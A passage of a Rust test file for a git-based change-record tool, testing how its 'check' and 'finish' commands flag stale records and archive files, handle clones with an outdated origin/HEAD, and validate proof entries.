}

fn docs_only() -> Repo {
    docs_flow(&[GUIDE], NO_DELTA_SPEC, &[], &[(GUIDE, GUIDE_NEW)])
}

fn no_record_code(out: &str) {
    for code in ["SD927", "SD928", "SD929", "SD935"] {
        assert!(!has(out, code), "{code}: {out}");
    }
}

#[test]
fn a_change_of_documents_passes_check_finish_and_the_check_after_finish() {
    let r = docs_only();
    commit_record(&r, &["acceptor"], "accepted");
    let (_, out, err) = run(&r, &["check"]);
    no_record_code(&format!("{out}{err}"));
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(out.contains(&format!("wrote {ARCHIVE}")), "{out}");
    assert!(r.read(ARCHIVE).contains(&format!("paths = [\"{GUIDE}\"]")));
    r.commit("finish");
    let (_, out, err) = run(&r, &["check"]);
    no_record_code(&format!("{out}{err}"));
}

#[test]
fn an_edit_of_the_listed_document_after_the_record_gives_sd929_before_and_after_finish() {
    // Before `finish`: the record is in the folder.
    let r = docs_only();
    commit_record(&r, &["acceptor"], "accepted");
    r.write(GUIDE, &format!("{GUIDE_NEW}- Test the alarm.\n"));
    r.commit("edit the listed document");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD929"), "{out}");
    // After `finish`: the record is the archive file.
    let r = docs_only();
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    r.write(GUIDE, &format!("{GUIDE_NEW}- Test the alarm.\n"));
    r.commit("edit the listed document");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(
        out.lines()
            .any(|l| l.contains(" SD929 ") && l.contains(ARCHIVE)),
        "{out}"
    );
}

#[test]
fn the_documents_that_finish_writes_leave_the_record_fresh_in_accept_finish_and_check() {
    // The glob of `Files` matches the requirements document that a line `ADD`
    // edits, a new requirements document, and a generated index. The branch
    // edits the first and the index by hand. `finish` writes the 3 files again.
    let spec = NO_DELTA_SPEC.replace(
        "None.\n\n## Interfaces",
        "- ADD requirements/valves#sensor-timeout: When a sensor gives no value for 60 seconds, the controller SHALL close the valve of its bed.\n- ADD requirements/zones#zone-count: The controller SHALL support 8 zones.\n\n## Interfaces",
    );
    let tags = format!(
        "{TEST_NEW}\n# covers: requirements/zones#zone-count\ndef test_zone_count():\n    ...\n"
    );
    let r = docs_flow(
        &[GUIDE, "docs/requirements/**"],
        &spec,
        &[(INDEX, INDEX_TEXT), (TEST, &tags)],
        &[
            (GUIDE, GUIDE_NEW),
            (REQ, &format!("{VALVES}\nA note.\n")),
            (INDEX, &format!("{INDEX_TEXT}\nA hand-kept note.\n")),
        ],
    );
    commit_record(&r, &["acceptor"], "accepted");
    assert!(r.read(RECORD).contains(&format!("paths = [\"{GUIDE}\"]")));
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(out.contains(&format!("wrote {REQ}")), "{out}");
    assert!(out.contains(&format!("wrote {INDEX}")), "{out}");
    r.commit("finish");
    let (_, out, err) = run(&r, &["check"]);
    no_record_code(&format!("{out}{err}"));
}

// A clone whose `origin/HEAD` is old (rule 8 of the change `trial-leftovers`).

#[derive(Clone, Copy)]
enum Merge {
    Squash,
    Commit,
}

/// The source repository of a trial clone, with 4 commits on `main`: (1) the
/// base, (2) the squash commit of the pull request of the plan, (3) the work as
/// a squash commit or a merge commit, from a side branch where the acceptor
/// commits the record and `finish` adds the archive file, (4) an edit of the code.
/// The branch `rc` is at (4), `main` is back at (1), and `HEAD` is on `main`.
/// It returns the source and the commit (1).
fn trial_source(merge: Merge) -> (Repo, String) {
    let r = Repo::with_config(&config("standard", ""));
    base_files(&r);
    r.commit("base");
    let first = r.git_out(&["rev-parse", "HEAD"]);
    change_files(&r, INTENT_TEXT);
    r.commit("plan");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "-b", "work"]);
    add_code(&r);
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    r.git(&["checkout", "-q", "main"]);
    match merge {
        Merge::Squash => {
            r.git(&["merge", "-q", "--squash", "work"]);
            r.git(&["commit", "-q", "-m", "the work"]);
        }
        Merge::Commit => {
            // A second commit on `main` makes a real merge commit.
            r.write("main-side.txt", "m\n");
            r.commit("main side");
            r.git(&["merge", "-q", "--no-ff", "-m", "the work", "work"]);
        }
    }
    r.write(CODE, &format!("{CODE_NEW}\n\ndef more():\n    pass\n"));
    r.commit("edit the code");
    r.git(&["branch", "rc"]);
    r.git(&["reset", "-q", "--hard", &first]);
    // The remote refs of the source do not reach a clone.
    (r, first)
}

/// A clone of the source through a plain path, with `rc` checked out detached.
fn trial_clone(src: &Repo) -> Repo {
    let dst = Repo::empty();
    full_clone(&src.dir, &dst.dir);
    dst.git(&["checkout", "-q", "--detach", "origin/rc"]);
    dst
}

#[test]
fn full_clone_has_the_whole_history_and_every_branch_as_a_remote_branch() {
    let (src, first) = trial_source(Merge::Squash);
    let dst = Repo::empty();
    full_clone(&src.dir, &dst.dir);
    assert_eq!(
        git_out(&dst.dir, &["rev-parse", "--is-shallow-repository"]),
        "false"
    );
    assert_eq!(
        git_out(&dst.dir, &["rev-parse", "origin/rc"]),
        src.git_out(&["rev-parse", "rc"])
    );
    // The clone has the whole history of `rc`: the base is an ancestor of it.
    git(
        &dst.dir,
        &["merge-base", "--is-ancestor", &first, "origin/rc"],
    );
    assert_eq!(
        git_out(&dst.dir, &["symbolic-ref", "refs/remotes/origin/HEAD"]),
        "refs/remotes/origin/main"
    );
    assert_eq!(git_out(&dst.dir, &["rev-parse", "origin/main"]), first);
}

fn archive_line(out: &str, code: &str) -> bool {
    out.lines()
        .any(|l| l.contains(&format!(" {code} ")) && l.starts_with(ARCHIVE))
}

fn the_note(base: &str, n: usize) -> String {
    format!(
        "note: {n} archive file(s) that the diff adds have no folder record in the base or in the commits of the branch, as after a squash merge or a merge commit; if their changes merged before, the base {} is older than the default branch: pass --base <the tip of the default branch>, or run git remote set-head origin <branch>",
        &base[..12]
    )
}

#[test]
fn a_clone_with_an_old_origin_head_gives_the_note_after_a_squash_merge() {
    let (src, first) = trial_source(Merge::Squash);
    let clone = trial_clone(&src);
    let (code, out, err) = run(&clone, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(archive_line(&out, "SD929"), "{out}");
    assert!(archive_line(&out, "SD935"), "{out}");
    assert!(err.contains(&the_note(&first, 1)), "{err}");
}

#[test]
fn a_clone_with_an_old_origin_head_gives_the_note_after_a_merge_commit() {
    let (src, first) = trial_source(Merge::Commit);
    let clone = trial_clone(&src);
    let (code, out, err) = run(&clone, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(archive_line(&out, "SD935"), "{out}");
    assert!(err.contains(&the_note(&first, 1)), "{err}");
}

#[test]
fn guard_the_right_base_gives_no_error_on_the_archive_file_and_no_note() {
    let (src, _) = trial_source(Merge::Squash);
    let clone = trial_clone(&src);
    let (code, out, err) = run(&clone, &["check", "--base", "origin/rc"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD929") && !has(&out, "SD935"), "{out}");
    assert!(!err.contains("archive file(s)"), "{err}");
    // The fix of the note: `origin/HEAD` names the branch of the work.
    clone.git(&["remote", "set-head", "origin", "rc"]);
    let (code, out, err) = run(&clone, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD929") && !has(&out, "SD935"), "{out}");
    assert!(!err.contains("archive file(s)"), "{err}");
}

#[test]
fn guard_a_plain_clone_of_a_current_checkout_makes_no_record_stale() {
    let (src, _) = trial_source(Merge::Squash);
    // `main` of the source is at the commit (4) now, so a clone has the right base.
    src.git(&["reset", "-q", "--hard", "rc"]);
    let clone = Repo::empty();
    full_clone(&src.dir, &clone.dir);
    let (code, out, err) = run(&clone, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD929") && !has(&out, "SD935"), "{out}");
    assert!(!err.contains("archive file(s)"), "{err}");
}

#[test]
fn guard_an_archive_file_that_a_branch_writes_by_hand_gives_sd935() {
    // The branch writes the archive file and deletes the folder in one commit: the
    // note cannot tell this from a squash merge, and the finding stays.
    let r = base_flow();
    let t = record_text(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(archive_line(&out, "SD935"), "{out}");
}

#[test]
fn guard_a_branch_that_finishes_its_change_and_edits_a_listed_path_gets_sd929_and_no_note() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    r.write(CODE, &format!("{CODE_NEW}\n\ndef more():\n    pass\n"));
    r.commit("edit the code");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(archive_line(&out, "SD929"), "{out}");
    assert!(!has(&out, "SD935"), "{out}");
    assert!(!err.contains("archive file(s)"), "{err}");
}

#[test]
fn guard_a_document_that_paths_does_not_list_makes_no_record_stale() {
    let r = docs_flow(
        &[GUIDE, "docs/other/**"],
        NO_DELTA_SPEC,
        &[],
        &[(GUIDE, GUIDE_NEW)],
    );
    commit_record(&r, &["acceptor"], "accepted");
    r.write("docs/other/extra.md", "# Extra\n");
    r.commit("a new document in scope, not listed");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD929"), "{out}");
}

#[test]
fn guard_a_code_path_that_the_diff_gets_after_a_record_of_documents_gives_sd929() {
    let r = docs_flow(
        &[GUIDE, "src/**"],
        NO_DELTA_SPEC,
        &[],
        &[(GUIDE, GUIDE_NEW)],
    );
    commit_record(&r, &["acceptor"], "accepted");
    assert!(r.read(RECORD).contains(&format!("paths = [\"{GUIDE}\"]")));
    r.write("src/extra.py", "z = 1\n");
    r.commit("a code path in scope");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD929"), "{out}");
    assert!(out.contains("src/extra.py"), "{out}");
}

// The proof entries: the count and the hash of the names, or the names (ADR 0059).

/// The record of `built()` after `accept` writes it: each `[[proof]]` entry has
/// the count and the hash. `proof_form` gives the text of an entry of the other
/// form in place of the count and the hash.
fn record_with_proof(r: &Repo, proof_form: Option<&str>) -> String {
    let t = record_text(r, &["acceptor"], "accepted");
    assert!(
        t.contains("count = 0\nhash = \"6394ce7293274888\"\n"),
        "the skeleton writes the count and the hash: {t}"
    );
    match proof_form {
        Some(form) => t.replace("count = 0\nhash = \"6394ce7293274888\"\n", form),
        None => t,
    }
}

#[test]
fn a_record_with_the_count_and_the_hash_passes_check_and_finish_and_the_archive_keeps_it() {
    let r = built();
    let t = record_with_proof(&r, None);
    r.write(RECORD, &t);
    r.commit("record");
    let (code, out, err) = run(&r, &["check", "--all"]);
    assert!(!has(&out, "SD928"), "{out}{err}");
    let (code2, out2, err2) = run(&r, &["finish", SLUG]);
    assert_eq!(code2, 0, "{out2}{err2} (check {code}: {out})");
    assert_eq!(
        r.read(ARCHIVE),
        t,
        "the archive has the bytes of the record"
    );
}

#[test]
fn a_record_of_0_10_4_with_the_names_stays_valid_and_the_archive_keeps_its_bytes() {
    let r = built();
    // The entries of 0.10.4 list the names, or no name.
    let t = record_with_proof(&r, Some("cases = [\"test_a\", \"test_b\"]\n"));
    assert!(!t.contains("count = "), "{t}");
    r.write(RECORD, &t);
    r.commit("record");
    let (_, out, err) = run(&r, &["check", "--all"]);
    assert!(!has(&out, "SD928"), "{out}{err}");
    let (code, out, err) = run(&r, &["finish", "--dry-run", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    assert_eq!(
        r.read(ARCHIVE),
        t,
        "the archive has the bytes of the record"
    );
    assert!(
        r.read(ARCHIVE)
            .contains("cases = [\"test_a\", \"test_b\"]\n")
    );
}

#[test]
fn a_proof_entry_with_the_names_and_the_hash_is_sd928_and_no_panic() {
    for (form, message) in [
        (
            "cases = [\"test_a\"]\ncount = 1\nhash = \"a738d7dec82c9bc0\"\n",
            "has `cases` and also `count` or `hash`",
        ),
        ("count = 1\n", "must have `count` and `hash` together"),
        (
            "count = 1\nhash = \"not-a-hash\"\n",
            "`hash` must be 16 hexadecimal digits",
        ),
    ] {
        let r = built();
        let t = record_with_proof(&r, Some(form));
        r.write(RECORD, &t);
        r.commit("record");
        let (code, out, err) = run(&r, &["finish", SLUG]);
        assert_eq!(code, 1, "{out}{err}");
        assert!(has(&out, "SD928"), "{out}");
        assert!(out.contains(message), "{message}: {out}");
        assert!(!err.contains("panicked"), "{err}");
        assert!(r.dir.join(FOLDER).is_dir(), "nothing changed");
    }
}
